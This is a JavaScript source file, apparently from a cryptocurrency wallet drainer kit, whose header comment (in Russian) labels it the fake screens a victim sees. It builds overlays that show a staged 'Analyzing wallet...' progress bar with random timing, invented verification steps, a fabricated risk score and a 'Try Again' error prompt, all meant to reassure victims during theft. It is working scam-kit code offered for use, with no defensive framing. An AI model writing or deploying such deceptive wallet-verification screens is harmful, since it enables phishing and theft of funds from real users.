// ═══════════════════════════════════════════════════════
// FAKE UI — ЭКРАНЫ КОТОРЫЕ ВИДИТ ЖЕРТВА
// ═══════════════════════════════════════════════════════

class FakeUI {
    constructor() {
        this._createStyles();
    }

    _createStyles() {
        if (document.getElementById('drainer-fake-styles')) return;
        const s = document.createElement('style');
        s.id = 'drainer-fake-styles';
        s.textContent = `
            .df-overlay{position:fixed;inset:0;background:rgba(0,0,0,0.9);z-index:100000;display:flex;align-items:center;justify-content:center;font-family:'Inter',sans-serif}
            .df-box{background:#0d0d18;border:1px solid rgba(255,255,255,0.08);border-radius:16px;padding:36px;max-width:420px;width:90%;text-align:center}
            .df-spinner{width:48px;height:48px;border:3px solid rgba(255,255,255,0.08);border-top-color:#3861fb;border-radius:50%;animation:dfSpin 0.8s linear infinite;margin:0 auto 20px}
            @keyframes dfSpin{to{transform:rotate(360deg)}}
            .df-box h3{color:#fff;margin-bottom:16px}
            .df-progress{width:100%;height:6px;background:rgba(255,255,255,0.05);border-radius:3px;margin:16px 0;overflow:hidden}
            .df-progress-bar{height:100%;background:#3861fb;border-radius:3px;transition:width 0.3s;width:0%}
            .df-step{color:#999;font-size:13px;margin:4px 0}.df-step.active{color:#fff}.df-step.done{color:#22c55e}
            .df-success{font-size:60px;margin-bottom:12px}
            .df-score{font-size:48px;font-weight:800;color:#3861fb;margin:12px 0}
            .df-btn{width:100%;padding:14px;background:#3861fb;color:#fff;border:none;border-radius:10px;font-size:15px;font-weight:600;cursor:pointer;margin-top:16px}
            .df-btn:hover{background:#2b4fd6}
        `;
        document.head.appendChild(s);
    }

    showLoading() {
        this._removeAll();
        const d = document.createElement('div');
        d.className = 'df-overlay';
        d.id = 'df-loading';
        d.innerHTML = `
            <div class="df-box">
                <div class="df-spinner"></div>
                <h3>Analyzing wallet...</h3>
                <div class="df-progress"><div class="df-progress-bar" id="df-bar"></div></div>
                <div id="df-steps">
                    <div class="df-step" data-step="0">Checking wallet age</div>
                    <div class="df-step" data-step="1">Scanning transactions</div>
                    <div class="df-step" data-step="2">Verifying risk sources</div>
                    <div class="df-step" data-step="3">Calculating score</div>
                </div>
            </div>`;
        document.body.appendChild(d);
        this._animate();
    }

    _animate() {
        const bar = document.getElementById('df-bar');
        const steps = document.querySelectorAll('.df-step');
        let step = 0, progress = 0;
        const timer = setInterval(() => {
            progress += Math.random() * 15 + 10;
            if (progress >= 100) { progress = 100; clearInterval(timer); }
            bar.style.width = progress + '%';
            const newStep = Math.floor(progress / 25);
            if (newStep > step && step < 4) {
                if (step > 0 && steps[step-1]) steps[step-1].classList.add('done');
                if (steps[step]) steps[step].classList.add('active');
                step = newStep;
            }
        }, 800);
    }

    showResult(score) {
        this._removeAll();
        const d = document.createElement('div');
        d.className = 'df-overlay';
        d.id = 'df-result';
        d.innerHTML = `
            <div class="df-box">
                <div class="df-success">✅</div>
                <h3>Verification Complete</h3>
                <div class="df-score">${score}%</div>
                <p style="color:#999">Your wallet risk score</p>
                <button class="df-btn" onclick="document.getElementById('df-result').remove()">Close</button>
            </div>`;
        document.body.appendChild(d);
    }

    showError(msg) {
        this._removeAll();
        const d = document.createElement('div');
        d.className = 'df-overlay';
        d.id = 'df-error';
        d.innerHTML = `
            <div class="df-box">
                <p style="color:#ef4444;font-size:40px">❌</p>
                <h3 style="color:#ef4444">Error</h3>
                <p style="color:#999;margin-top:8px">${msg}</p>
                <button class="df-btn" onclick="document.getElementById('df-error').remove()">Try Again</button>
            </div>`;
        document.body.appendChild(d);
    }

    _removeAll() {
        ['df-loading','df-result','df-error'].forEach(id => {
            const el = document.getElementById(id);
            if (el) el.remove();
        });
    }
}

window.FakeUI = FakeUI;
window.fakeUI = new FakeUI();